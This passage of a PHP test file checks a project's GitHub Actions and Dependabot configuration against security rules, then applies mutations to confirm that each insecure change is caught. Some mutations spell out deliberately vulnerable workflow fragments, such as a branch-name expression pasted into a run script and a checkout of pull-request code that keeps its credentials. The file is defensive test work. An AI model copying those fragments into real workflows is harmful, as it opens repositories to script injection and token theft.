    $recheckAt = strpos($merge, 'gh api "repos/${REPOSITORY}/compare/${BASE}...${HEAD_SHA}" --jq .behind_by'); // The second look.
    $mergeAt   = strpos($merge, 'gh pr merge'); // The merge itself.
    if ($recheckAt === false || $mergeAt === false || $recheckAt > $mergeAt) // Missing, or after the merge.
    {
        $problems[] = 'the "merge" job does not check again, just before merging, that the pull request is up to date'; // Another merge may have moved the branch.
    }
    if (!str_contains($merge, 'if [ "${behind}" != "0" ]')) // Only exactly 0 may go on.
    {
        $problems[] = 'the "merge" job does not stop unless the pull request is behind by exactly 0'; // Unreadable must stop too.
    }

    // The rebase request: asked by the decision, at most once per commit.
    $rebaseNeeds = array(
        'echo "rebase=false" >> "${GITHUB_OUTPUT}"'                => array($decide, 'the "decide" job does not answer "rebase=false" first'),
        'if [ "${decided}" -eq 4 ]'                                 => array($decide, 'the "decide" job does not act on "only behind" (exit 4)'),
        'echo "behind=true" >> "${GITHUB_OUTPUT}"'                  => array($merge, 'the "merge" job does not hand a pull request that fell behind to the "rebase" job'),
        "needs.decide.outputs.rebase == 'true'"                     => array($rebase, 'the "rebase" job is not gated on the decision'),
        "needs.merge.outputs.behind == 'true'"                      => array($rebase, 'the "rebase" job does not cover a pull request that fell behind at merge time'),
        '      group: dependabot-rebase-${{ needs.decide.outputs.number }}' => array($rebase, 'rebase requests for one pull request are not taken one at a time'),
        'startswith(\"@dependabot rebase\")'                       => array($rebase, 'the "rebase" job does not look for an earlier request'),
        '.created_at >= \"${written}\"'                            => array($rebase, 'the "rebase" job does not limit itself to one request per commit'),
        'GH_TOKEN="${AUTOMERGE_TOKEN}" gh pr comment'               => array($rebase, 'the rebase request is not written with AUTOMERGE_TOKEN'),
        '--body "@dependabot rebase"'                               => array($rebase, 'the rebase request is not the exact command'),
        'gh issue create'                                           => array($rebase, 'the "rebase" job raises no issue when it cannot ask'),
        'contains(\"Commit: ${HEAD_SHA}\")'                        => array($rebase, 'the "rebase" job can repeat the same commit on the issue'),
        '"OPEN ${HEAD_SHA}"'                                        => array($rebase, 'the "rebase" job does not check the pull request is still open at the checked commit'),
    );
    foreach ($rebaseNeeds as $needle => $where) // Each must-have.
    {
        if (!str_contains($where[0], $needle)) // Missing.
        {
            $problems[] = $where[1]; // Say which.
        }
    }
    if (preg_match('/(always|failure)\(/', $rebase) === 1) // Could run after a failed decision.
    {
        $problems[] = 'the "rebase" job uses always() or failure()'; // Only !cancelled() is allowed, with the gates above.
    }
    if (str_contains($rebase, 'gh pr merge') || str_contains($rebase, 'actions/checkout') || str_contains($rebase, 'contents: write')) // More than it needs.
    {
        $problems[] = 'the "rebase" job merges, checks out code or may write contents'; // It only comments.
    }
    if (preg_match('/^    permissions:\n      contents: read[^\n]*\n      pull-requests: write\n      issues: write\n(?!      )/m', $rebase) !== 1) // Exactly these two.
    {
        $problems[] = 'the "rebase" job\'s permissions are not exactly contents read, pull-requests and issues write'; // Least permission.
    }

    if (count(_g2mlDependabotMergeTestExpressionsInScripts($text)) > 0) // An expression pasted into a script.
    {
        $problems[] = 'a run: script contains a ${{ }} expression'; // Values go through env: only.
    }

    if (!str_contains($decide, 'cancel-in-progress: false')) // A running decision could be thrown away.
    {
        $problems[] = 'a running decision can be cancelled by a newer start'; // It must finish.
    }

    if (!str_contains($merge, '      group: dependabot-merge-${{ needs.decide.outputs.base }}')) // Two merges into one branch could race.
    {
        $problems[] = 'merges into one branch are not taken one at a time'; // One branch, one merge at a time.
    }

    if (!str_contains($merge, '--json state') || strpos($merge, '--json state') > strpos($merge, 'gh pr merge')) // Could try to merge twice.
    {
        $problems[] = 'the merge does not first check the pull request is still open'; // Two decisions could both say yes.
    }

    return $problems; // All of them.
}

test('dependabot-auto-merge.yml: started only by finished workflows, never runs the pull request\'s code (D-143)', function (): void
{
    $problems = _g2mlDependabotMergeTestWorkflowProblems(_g2mlDependabotMergeTestRead('.github/workflows/dependabot-auto-merge.yml')); // Check the real file.
    assert_same('', implode(' | ', $problems)); // Every rule holds.
});

test('dependabot-auto-merge.yml rules: each way of breaking the design is noticed (D-143)', function (): void
{
    $real = _g2mlDependabotMergeTestRead('.github/workflows/dependabot-auto-merge.yml'); // The real file.

    // Each entry: a label, text to find, text to put there.
    $mutations = array(
        array('a pull_request trigger added',  "    types:\n      - completed\n", "    types:\n      - completed\n  pull_request:\n"),
        array('pull_request_target added',     "    types:\n      - completed\n", "    types:\n      - completed\n  pull_request_target:\n"),
        array('a workflow dropped',            "      - Lint Workflows\n", ""),
        array('workflow files not listed',     "contents/.github/workflows?ref=\${base}", "contents/.github?ref=\${base}"),
        array('top-level write',               "permissions:\n  contents: read\n\njobs:", "permissions:\n  contents: write\n\njobs:"),
        array('top-level extra permission',    "permissions:\n  contents: read\n\njobs:", "permissions:\n  contents: read\n  pull-requests: write\n\njobs:"),
        array('decide may write',              "      pull-requests: read\n      actions: read", "      pull-requests: write\n      actions: read"),
        array('any actor accepted',            "github.event.workflow_run.actor.login == 'dependabot[bot]' &&", ""),
        array('waits for ever',                "[ \"\${attempt}\" -ge 20 ]", "false"),
        array('no open check before merging',  "--json state", "--json title"),
        array('concurrency dropped',           "      group: dependabot-auto-merge-", "      group: other-"),
        array('merges into a branch race',     "      group: dependabot-merge-", "      group: other-merge-"),
        array('up-to-date check dropped',      "compare/\${base}...\${HEAD_SHA}", "commits/\${HEAD_SHA}"),
        array('failed runs accepted',          "github.event.workflow_run.conclusion == 'success' &&", ""),
        array('forks accepted',                "github.event.workflow_run.head_repository.full_name == github.repository", "true"),
        array('pull request code checked out', "        with:\n          persist-credentials: false\n", "        with:\n          ref: \${{ github.event.workflow_run.head_sha }}\n          persist-credentials: false\n"),
        array('checkout keeps the token',      "          persist-credentials: false\n", "          persist-credentials: true\n"),
        array('no safe answer first',          "          echo \"merge=false\" >> \"\${GITHUB_OUTPUT}\"\n", ""),
        array('script skipped',                "php scripts/ci-dependabot-merge.php decide", "true"),
        array('merge not gated',               "    if: needs.decide.outputs.merge == 'true'\n", "    if: always()\n"),
        array('merge does not wait',           "    needs: decide\n", ""),
        array('merge checks out code',         "    steps:\n      # --match-head-commit", "    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n      # --match-head-commit"),
        array('any commit merged',             " --match-head-commit \"\${HEAD_SHA}\"", ""),
        array('expression pasted in a script', "          echo \"Started because", "          echo \"\${{ github.event.workflow_run.head_branch }}\"\n          echo \"Started because"),
        array('decisions overlap',             "  cancel-in-progress: false\n", "  cancel-in-progress: true\n"),
        array('no second up-to-date look',     "behind=\"\$(gh api \"repos/\${REPOSITORY}/compare/\${BASE}...\${HEAD_SHA}\" --jq .behind_by)\"", "behind=0"),
        array('behind merged anyway',          "if [ \"\${behind}\" != \"0\" ]", "if false"),
        array('decide uses always()',          "    if: >-\n      github.event.workflow_run.conclusion", "    if: >-\n      always() &&\n      github.event.workflow_run.conclusion"),
        array('exit 4 ignored',                "if [ \"\${decided}\" -eq 4 ]", "if false"),
        array('rebase job dropped',            "  rebase:\n    name: Ask for a rebase", "  other:\n    name: Ask for a rebase"),
        array('rebase not gated',              "needs.decide.outputs.rebase == 'true'", "true"),
        array('rebase asked every time',       ".created_at >= \\\"\${written}\\\"", "true"),
        array('rebase with own token',         "GH_TOKEN=\"\${AUTOMERGE_TOKEN}\" gh pr comment", "gh pr comment"),
        array('no issue when it cannot ask',   "gh issue create", "echo"),
        array('rebase job may write code',     "      pull-requests: write\n      issues: write\n", "      actions: write\n      pull-requests: write\n      issues: write\n"),
        array('rebase job cannot read commits', "      contents: read        # To read the date of the commit (the repository is private).\n", ''),
        array('rebase job runs after failure', "      !cancelled() &&\n", "      always() &&\n"),
        array('rule only in a comment',        "      github.event.workflow_run.conclusion == 'success' &&\n", "      # github.event.workflow_run.conclusion == 'success' &&\n"),
    );

    assert_same(array(), _g2mlDependabotMergeTestWorkflowProblems($real), 'The real file must pass before mutating it'); // Starting point.

    foreach ($mutations as $mutation) // Each way of breaking it.
    {
        assert_true(str_contains($real, $mutation[1]), 'Mutation "' . $mutation[0] . '" no longer matches the file; update it'); // Still meaningful.
        $broken = str_replace($mutation[1], $mutation[2], $real); // Break it.
        assert_true(count(_g2mlDependabotMergeTestWorkflowProblems($broken)) > 0, 'Not noticed: ' . $mutation[0]); // Must be noticed.
    }
});

test('the names the merge rules rely on match the real workflows (D-143)', function (): void
{
    $texts = array(); // Workflow name => file text.

    foreach (glob(dirname(__DIR__, 2) . '/.github/workflows/*.yml') as $file) // Each workflow.
    {
        $text  = (string) file_get_contents($file); // Its text.
        $match = array(); // Its name line.

        if (preg_match('/^name:\s*"?([^"\n]+?)"?\s*$/m', $text, $match) === 1) // Named.
        {
            $texts[$match[1]] = $text; // Keep it.
        }
    }

    $mainRules = g2mlDependabotMerge_branchRules()['main']; // This tree is main's.
    $files     = array_map('basename', glob(dirname(__DIR__, 2) . '/.github/workflows/*.yml')); // The real files.
    sort($files); // Same order as the table.
    assert_same($files, $mainRules['workflowFiles'], 'main\'s workflow files differ from the merge rules; update the table'); // Same list.

    foreach ($mainRules['workflows'] as $name) // Each of main's required workflows.
    {
        assert_true(isset($texts[$name]), 'No workflow is named "' . $name . '"'); // It exists.

        // Plain trigger, or only a paths filter for the workflow files: a
        // Dependabot update changes nothing else, so that always runs for it.
        $block = array(); // The lines under "pull_request:".
        assert_true(preg_match('/^  pull_request:[ \t]*$((?:\n    .*|\n[ \t]*)*)/m', _g2mlDependabotMergeTestStrip($texts[$name]), $block) === 1, $name . ' has no pull_request trigger'); // There.
        assert_true(in_array(trim($block[1]), array('', "paths:\n      - '.github/workflows/**'"), true), $name . ' has a pull_request filter that could skip a Dependabot update'); // Always runs.
    }

    // Every workflow a pull request can start must also start a decision, or it
    // could finish last and leave the pull request waiting for ever.
    $merge   = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/workflows/dependabot-auto-merge.yml')); // The trigger list.
    $exempt  = array('PHP Lint' => 'starts only for changed .php files, which Dependabot never changes'); // Never runs on a Dependabot commit.

    foreach ($texts as $name => $text) // Each workflow.
    {
        if (preg_match('/^  pull_request:/m', _g2mlDependabotMergeTestStrip($text)) === 1 && !isset($exempt[$name])) // A pull request can start it.
        {
            assert_true(preg_match('/^      - ' . preg_quote($name, '/') . '\s*$/m', $merge) === 1, '"' . $name . '" can run on a Dependabot pull request but does not start a decision'); // Listed.
        }
    }

    $all = implode("\n", $texts); // Every workflow's text.

    // Each of main's required checks, and the job "name:" line it comes from.
    // alpha's and release-candidate's checks cannot be checked from main's
    // files, because their workflow files are not here.
    $sources = array(
        'Frontend (ubuntu-latest)' => '    name: Frontend',
        'Backend (ubuntu-latest)'  => '    name: Backend',
        'actionlint'               => '    name: actionlint',
    );

    assert_same(array_keys($sources), $mainRules['checks'], 'The required checks and this list differ; update both'); // Same list.

    foreach ($sources as $check => $line) // Each required check.
    {
        assert_true(preg_match('/^' . preg_quote($line, '/') . '\s*$/m', $all) === 1, 'No job makes the check "' . $check . '"'); // It is made.
    }
});

/**
 * Lists what is wrong with a dependabot.yml text (comments already removed).
 *
 * The rules: one github-actions entry per branch; the entry for main (the
 * default branch) has NO target-branch, because GitHub's documentation says an
 * entry that sets target-branch stops applying its options to security
 * updates, so a security group there would be silently ignored; the other three
 * name alpha, beta and release-candidate; every entry has a 7-day cooldown and
 * puts every version update into the routine group; only the main entry has a
 * security group.
 *
 * @param  string $text The file without comments.
 * @return array<int,string> One sentence per problem; empty when it is right.
 */
function _g2mlDependabotMergeTestConfigProblems(string $text): array
{
    $problems = array(); // Nothing wrong yet.
    $entries  = preg_split('/^  - package-ecosystem:/m', $text); // One piece per entry.
    array_shift($entries); // The part before the first entry.
    $group    = g2mlDependabotMerge_routineGroup(); // The routine group's name.
    $targets  = array(); // Branches seen.
    $security = '/^      security-action-fixes:\n        applies-to: security-updates\n        patterns:\n          - "\*"\s*$/m'; // The security group.

    if (count($entries) !== 4) // One per branch.
    {
        $problems[] = 'There must be one entry per branch, found ' . count($entries); // Wrong count.
    }

    foreach ($entries as $entry) // Each entry.
    {
        $match  = array(); // Its branch.
        $branch = 'main'; // No target-branch means the default branch.
        if (preg_match('/^    target-branch:/m', $entry) === 1) // It names one.
        {
            if (preg_match('/^    target-branch: "([^"]+)"\s*$/m', $entry, $match) === 1) // In the usual form.
            {
                $branch = $match[1]; // Keep the name.
                if ($branch === 'main') // Named although it is the default.
                {
                    $problems[] = 'The main entry must not set target-branch, or its security group stops applying'; // Fault seen in review.
                }
            }
            else
            {
                $problems[] = 'A target-branch is not written as target-branch: "name"'; // Cannot read it.
            }
        }
        $targets[] = $branch; // Keep it.

        if (str_contains($entry, '"github-actions"') === false) // The only ecosystem.
        {
            $problems[] = $branch . ' is not a github-actions entry'; // Wrong ecosystem.
        }
        if (preg_match('/^    cooldown:\n      default-days: 7\s*$/m', $entry) !== 1) // Cooldown.
        {
            $problems[] = $branch . ' has no 7-day cooldown'; // Missing.
        }
        if (preg_match('/^    groups:\n      ' . preg_quote($group, '/') . ':\n        applies-to: version-updates\n        patterns:\n          - "\*"\s*$/m', $entry) !== 1) // One pull request per branch.
        {
            $problems[] = $branch . ' does not put every version update into the one group "' . $group . '"'; // Missing.
        }

        $hasSecurity = (preg_match('/applies-to: security-updates/', $entry) === 1); // Any security group.
        if ($branch === 'main') // Security updates only ever go to main.
        {
            if (preg_match($security, $entry) !== 1) // The one security group.
            {
                $problems[] = 'main does not put every security update into one group'; // Missing.
            }
        }
        else
        {
            if ($hasSecurity === true) // Would be ignored by GitHub.
            {
                $problems[] = $branch . ' has a security group, which GitHub ignores on an entry with target-branch'; // Misleading.
            }
        }
    }

    sort($targets); // Any order.
    $expected = g2mlDependabotMerge_branches(); // The four.
    sort($expected); // Same order.
    if ($expected !== $targets) // Exactly the four, once each.
    {
        $problems[] = 'The entries cover ' . implode(', ', $targets) . ' instead of ' . implode(', ', $expected); // Wrong set.
    }

    return $problems; // Everything found.
}

test('dependabot.yml: four branches, a 7-day cooldown, one group per branch, and the names the other files use (D-143)', function (): void
{
    $text  = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/dependabot.yml')); // Without comments.
    $group = g2mlDependabotMerge_routineGroup(); // The routine group's name.

    assert_same(array(), _g2mlDependabotMergeTestConfigProblems($text)); // The real file is right.

    $backport = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/workflows/backport-dependencies.yml')); // The backport workflow.
    assert_contains('contains("/' . $group . '-")', $backport, 'The backport workflow must skip the routine group by the same name'); // Same name.
    assert_false(str_contains('security-action-fixes', $group), 'The security group\'s name must not contain the routine one, or security fixes would not be copied'); // Kept apart.
});

test('dependabot.yml checker: catches a security group that GitHub would ignore', function (): void
{
    $text = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/dependabot.yml')); // Without comments.

    // Give the main entry target-branch: "main" (the fault found in review).
    $named = preg_replace('/^(  - package-ecosystem: "github-actions"\n    directory: "\/"\n)(    schedule:)/m', '$1    target-branch: "main"' . "\n" . '$2', $text, 1); // First entry only.
    assert_true($named !== $text, 'The mutation did not apply'); // It changed something.
    assert_true(count(_g2mlDependabotMergeTestConfigProblems($named)) > 0, 'target-branch on the main entry was not caught'); // Caught.

    // Move the security group to the alpha entry.
    $alpha = str_replace('    target-branch: "alpha"', '    target-branch: "alpha"' . "\n" . '    groups:' . "\n" . '      security-action-fixes:' . "\n" . '        applies-to: security-updates' . "\n" . '        patterns:' . "\n" . '          - "*"', $text); // Extra group.
    assert_true($alpha !== $text, 'The second mutation did not apply'); // It changed something.
    assert_true(count(_g2mlDependabotMergeTestConfigProblems($alpha)) > 0, 'A security group on alpha was not caught'); // Caught.

    // Drop the security group from main.
    $none = preg_replace('/^      security-action-fixes:\n        applies-to: security-updates\n        patterns:\n          - "\*"\n/m', '', $text); // Removed.
    assert_true($none !== $text, 'The third mutation did not apply'); // It changed something.
    assert_true(count(_g2mlDependabotMergeTestConfigProblems($none)) > 0, 'A missing security group was not caught'); // Caught.
});

test('backport-dependencies.yml: can be asked by number, copies only security fixes, and an empty pick is not a conflict (D-143)', function (): void
{
    $text = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/workflows/backport-dependencies.yml')); // Without comments.

    assert_true(preg_match('/^  workflow_dispatch:\n    inputs:\n      pr_number:/m', $text) === 1, 'It cannot be asked for a pull request by number'); // For the auto-merge workflow.
    assert_contains('*[!0-9]*)', $text, 'The number must be checked to be digits only'); // Input checked.
    assert_contains('.user.login == "dependabot[bot]"', $text, 'A Dependabot security update must be recognised by its author'); // Who.
    assert_contains('any(. == "security")', $text, 'A person can mark a fix with the security label'); // Override.
    assert_false(str_contains($text, '"infrastructure"'), 'The infrastructure label no longer copies a pull request'); // Narrowed.
    assert_contains('MERGE_SHA: ${{ needs.find.outputs.merge_sha }}', $text, 'The commit copied must be the one the pull request merged'); // Right commit.
    assert_contains('ALREADY_THERE="yes"', $text, 'An empty cherry-pick must be treated as "already there"'); // No false alarm.
    assert_contains('git rev-parse -q --verify CHERRY_PICK_HEAD', $text, 'Only a pick that stopped part-way, empty, counts as "already there"'); // Not any failure.
    assert_contains('startswith("backport/security/")', $text, 'An open backport pull request for the branch must be reused'); // One per branch.
    assert_contains('group: backport-to-${{ matrix.target }}', $text, 'Backports to one branch must run one at a time'); // No race.
    assert_true(preg_match('/^          set \+e\n          git push -u origin/m', $text) === 1, 'A refused push must be caught and explained'); // Plain message.
});

test('security-scan.yml: weekly, all four branches, three checks, one report that fails loudly (D-142)', function (): void
{
    $text   = _g2mlDependabotMergeTestStrip(_g2mlDependabotMergeTestRead('.github/workflows/security-scan.yml')); // Without comments.
    $jobs   = array('secret-search', 'code-scan', 'copied-libraries'); // The three checks.
    $report = _g2mlDependabotMergeTestJob($text, 'report'); // The report job.

    assert_true(preg_match("/^  schedule:\n    - cron: '[^']+'\n  workflow_dispatch:/m", $text) === 1, 'It must run weekly and by hand'); // Triggers.
    assert_true(preg_match('/^permissions:\n  contents: read\n(?!  )/m', $text) === 1, 'Top-level permissions must only read'); // Least permission.

    foreach ($jobs as $key) // Each check.
    {
        $job = _g2mlDependabotMergeTestJob($text, $key); // Its text.
        assert_true($job !== '', 'Job ' . $key . ' is missing'); // There.
        assert_contains('        branch: [main, alpha, beta, release-candidate]', $job, $key . ' must cover the four branches'); // Four branches.
        assert_contains('origin/${BRANCH}', $job, $key . ' must read the branch it checks'); // The right code.
        assert_false(str_contains($job, 'ref: ${{ matrix.branch }}'), $key . ' must not check another branch out'); // Read as data only.
        assert_false(str_contains($job, 'continue-on-error'), $key . ' must not hide a failure'); // Fails loudly.
        assert_false(str_contains($job, 'permissions:'), $key . ' must not ask for more than the top-level read'); // Read only.
        assert_same(substr_count($job, 'actions/checkout@'), substr_count($job, 'persist-credentials: false'), $key . ': every checkout must not store a token'); // No stored token.
        assert_contains('    needs:', $report); // The report waits.
        assert_contains('      - ' . $key . "\n", $report, 'The report does not wait for ' . $key); // For each check.
    }

    assert_contains('--log-opts="origin/${BRANCH}"', _g2mlDependabotMergeTestJob($text, 'secret-search'), 'The secret search must read only the branch\'s own history'); // Per branch.
    assert_contains("grep -qE ' ERR | 0 commits scanned'", _g2mlDependabotMergeTestJob($text, 'secret-search'), 'A search that read nothing must fail'); // gitleaks exits 0.
    assert_contains('vulnerabilities', _g2mlDependabotMergeTestJob($text, 'copied-libraries'), 'The OSV question must be asked'); // OSV.
    assert_contains('semgrep', _g2mlDependabotMergeTestJob($text, 'code-scan'), 'Semgrep must run'); // Semgrep.
    assert_contains('runs-on: ubuntu-24.04', _g2mlDependabotMergeTestJob($text, 'code-scan'), 'Semgrep needs Python older than 3.14'); // Fixed image.
    assert_contains('setuptools<81', _g2mlDependabotMergeTestJob($text, 'code-scan'), 'Semgrep needs pkg_resources'); // Older setuptools.
    assert_contains('    if: ${{ !cancelled() }}', $report, 'The report must run even when a check failed, but not after a cancel'); // Reports failures.
    assert_contains('jobs?filter=latest', $report, 'The report must read the newest attempt of each job'); // Re-runs count.
    assert_contains("      issues: write\n", $report, 'The report must be able to open an issue'); // Issue.
    assert_same(1, substr_count($text, 'issues: write'), 'Only the report may write issues'); // Least permission.
    assert_contains('EXPECTED=' . (count($jobs) * 4), $report, 'The report must expect three checks on four branches'); // A missing check is noticed.
    assert_true(preg_match('/^          exit 1\s*$/m', $report) === 1, 'The report must fail the run when something failed'); // Fails loudly.
});
